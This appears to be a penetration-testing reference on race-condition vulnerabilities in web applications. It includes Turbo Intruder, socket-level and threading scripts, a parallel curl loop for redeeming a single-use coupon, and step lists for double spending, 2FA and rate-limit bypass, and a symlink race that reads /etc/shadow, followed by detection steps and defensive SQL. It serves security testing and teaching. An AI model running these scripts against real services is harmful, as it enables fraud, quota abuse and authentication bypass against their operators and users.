# Race Conditions

## Overview

Race conditions occur when the outcome of a process depends on the timing or ordering of events that execute concurrently. In web applications, this happens when multiple requests are processed simultaneously, and the application fails to properly synchronize access to shared resources.

## Types of Race Conditions

### TOCTOU (Time-of-Check to Time-of-Use)

The state changes between when a condition is checked and when the result is used.

```
Thread 1: CHECK balance >= $100  (TRUE - balance is $500)
Thread 2: CHECK balance >= $100  (TRUE - balance is $500)
Thread 1: DEDUCT $100           (balance = $400)
Thread 2: DEDUCT $100           (balance = $300)
// Both succeed, but only $100 should have been deducted
// or: both withdraw full amount that was only available once
```

### Limit Overrun / Double Spending

Bypass rate limits, usage quotas, or financial constraints.

```
# Coupon code single-use bypass
# Send multiple redemption requests simultaneously
# All requests check "coupon not used" before any marks it as used

# Gift card / balance manipulation
# Simultaneously initiate multiple transfers from same balance
# All pass the balance check before any deduction occurs
```

### Duplicate Actions

```
# Vote multiple times (bypass one-vote-per-user)
# Follow/unfollow race to inflate follower count
# Like a post multiple times
# Create duplicate accounts
# Claim a reward multiple times
```

## Testing Methodology

### Single-Packet Attack (Burp Suite Turbo Intruder)

Send multiple requests in a single TCP packet to ensure they arrive at the server simultaneously, minimizing network jitter:

```python
# Turbo Intruder script - single-packet attack
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          engine=Engine.BURP2)

    # Queue multiple identical requests
    for i in range(20):
        engine.queue(target.req)

    # Send all at once using single-packet technique
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### HTTP/2 Single-Packet Attack

HTTP/2 multiplexing allows sending multiple requests over a single connection simultaneously:

```python
# Turbo Intruder - HTTP/2 single packet
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          engine=Engine.BURP2)

    for i in range(30):
        engine.queue(target.req, gate='race1')

    engine.openGate('race1')
```

### Last-Byte Synchronization

Send all request data except the last byte, then send all last bytes simultaneously:

```python
# Python implementation
import socket
import threading

def send_request_except_last(sock, request):
    sock.send(request[:-1])
    return sock

def send_last_byte(sock, request):
    sock.send(request[-1:])

# Prepare all connections
sockets = []
for i in range(20):
    s = socket.socket()
    s.connect((target, port))
    send_request_except_last(s, request)
    sockets.append(s)

# Release all last bytes simultaneously
threads = []
for s in sockets:
    t = threading.Thread(target=send_last_byte, args=(s, request))
    threads.append(t)

for t in threads:
    t.start()

for t in threads:
    t.join()
```

### Python Threading

```python
import requests
import threading

url = "https://target.com/api/redeem-coupon"
headers = {"Cookie": "session=abc123"}
data = {"coupon": "DISCOUNT50"}
results = []

def send_request():
    r = requests.post(url, headers=headers, data=data)
    results.append(r.status_code)

threads = []
for i in range(50):
    t = threading.Thread(target=send_request)
    threads.append(t)

# Start all threads as close together as possible
for t in threads:
    t.start()

for t in threads:
    t.join()

print(f"Success count: {results.count(200)}")
```

### Using curl in Parallel

```bash
# Send 20 requests in parallel using background processes
for i in $(seq 1 20); do
  curl -s -X POST https://target.com/api/redeem \
    -H "Cookie: session=abc123" \
    -d "coupon=DISCOUNT50" &
done
wait
```

## Common Race Condition Scenarios

### Financial / E-Commerce

```
# Double spending
1. Check account balance (balance = $100)
2. Simultaneously send two $100 transfer requests
3. Both pass balance check, both execute
4. Result: $200 transferred from $100 balance

# Coupon/promo code reuse
1. Apply single-use coupon code to order
2. Send 10 simultaneous requests to apply same coupon
3. Multiple applications succeed before DB marks coupon as used

# Gift card race
1. Transfer gift card balance to multiple accounts simultaneously
```

### Authentication / Authorization

```
# Password reset race
1. Request password reset
2. Simultaneously use the reset token multiple times
3. Token may not be invalidated fast enough

# Session race
1. Log in and simultaneously access an admin endpoint
2. Session may be in a partially initialized state with elevated privileges

# 2FA bypass
1. Submit correct 2FA code
2. Simultaneously access the authenticated page
3. May bypass the 2FA completion check
```

### Rate Limiting Bypass

```
# Brute force despite rate limits
1. Send many login attempts simultaneously
2. All requests are processed before rate limit counter updates
3. Effectively bypasses per-second or per-minute limits

# API quota bypass
1. Free tier allows 100 API calls
2. Send 200 calls simultaneously
3. All 200 may execute before quota enforcement
```

### File Operations

```
# Symlink race (TOCTOU)
1. Application checks if file is safe to read
2. Between check and read, replace file with symlink to /etc/shadow
3. Application reads /etc/shadow

# File upload race
1. Upload file to temp location
2. Application scans file for malware
3. Before scan completes, access the file at temp location
4. Execute payload before cleanup
```

### Database Race Conditions

```
# Inventory/stock bypass
1. Only 1 item in stock
2. Send 5 simultaneous purchase requests
3. All 5 check stock > 0 (true), all 5 process
4. 5 items sold when only 1 existed

# User registration
1. Check if username is available
2. Between check and insert, another request takes the username
3. Duplicate usernames or error handling issues

# Voting / Rating
1. Check if user already voted
2. Send 10 votes simultaneously
3. All pass the "not yet voted" check
```

## Detection Methodology

1. **Identify state-changing operations** that have business logic constraints (single-use, limited quantity, balance checks)
2. **Determine the window**: what happens between the check and the action?
3. **Send concurrent requests**: use Turbo Intruder, threading, or parallel curl
4. **Analyze results**: look for duplicate actions, over-deductions, or bypassed limits
5. **Vary timing**: try different numbers of concurrent requests (10, 20, 50, 100)
6. **Check for partial updates**: some fields may update atomically while others don't

## Key Indicators of Vulnerability

- Application uses optimistic concurrency (no locks)
- Check-then-act patterns without transactions
- Non-atomic read-modify-write operations
- In-memory caching of values that should be checked in DB
- Multiple steps in a process (check -> process -> update)

## Mitigation Awareness (Understanding Defenses)

Understanding defenses helps identify when they are absent:

```
# Proper: Database-level atomic operations
UPDATE accounts SET balance = balance - 100 WHERE id = 1 AND balance >= 100;
# Only one request can succeed

# Proper: Pessimistic locking
SELECT balance FROM accounts WHERE id = 1 FOR UPDATE;
# Row is locked until transaction completes

# Proper: Unique constraints
ALTER TABLE coupon_uses ADD CONSTRAINT unique_use UNIQUE (coupon_id, user_id);
# Database prevents duplicates

# Proper: Idempotency keys
# Each request has a unique key; server rejects duplicate keys
```

## Tools

- **Burp Suite Turbo Intruder**: Single-packet attack, HTTP/2 racing
- **Burp Suite Repeater**: Send group of requests in parallel (tab group feature)
- **race-the-web**: CLI tool for testing race conditions
- **racepwn**: Race condition exploitation framework
- **Python requests + threading**: Custom race condition scripts
- **curl**: Quick parallel request testing with backgrounding
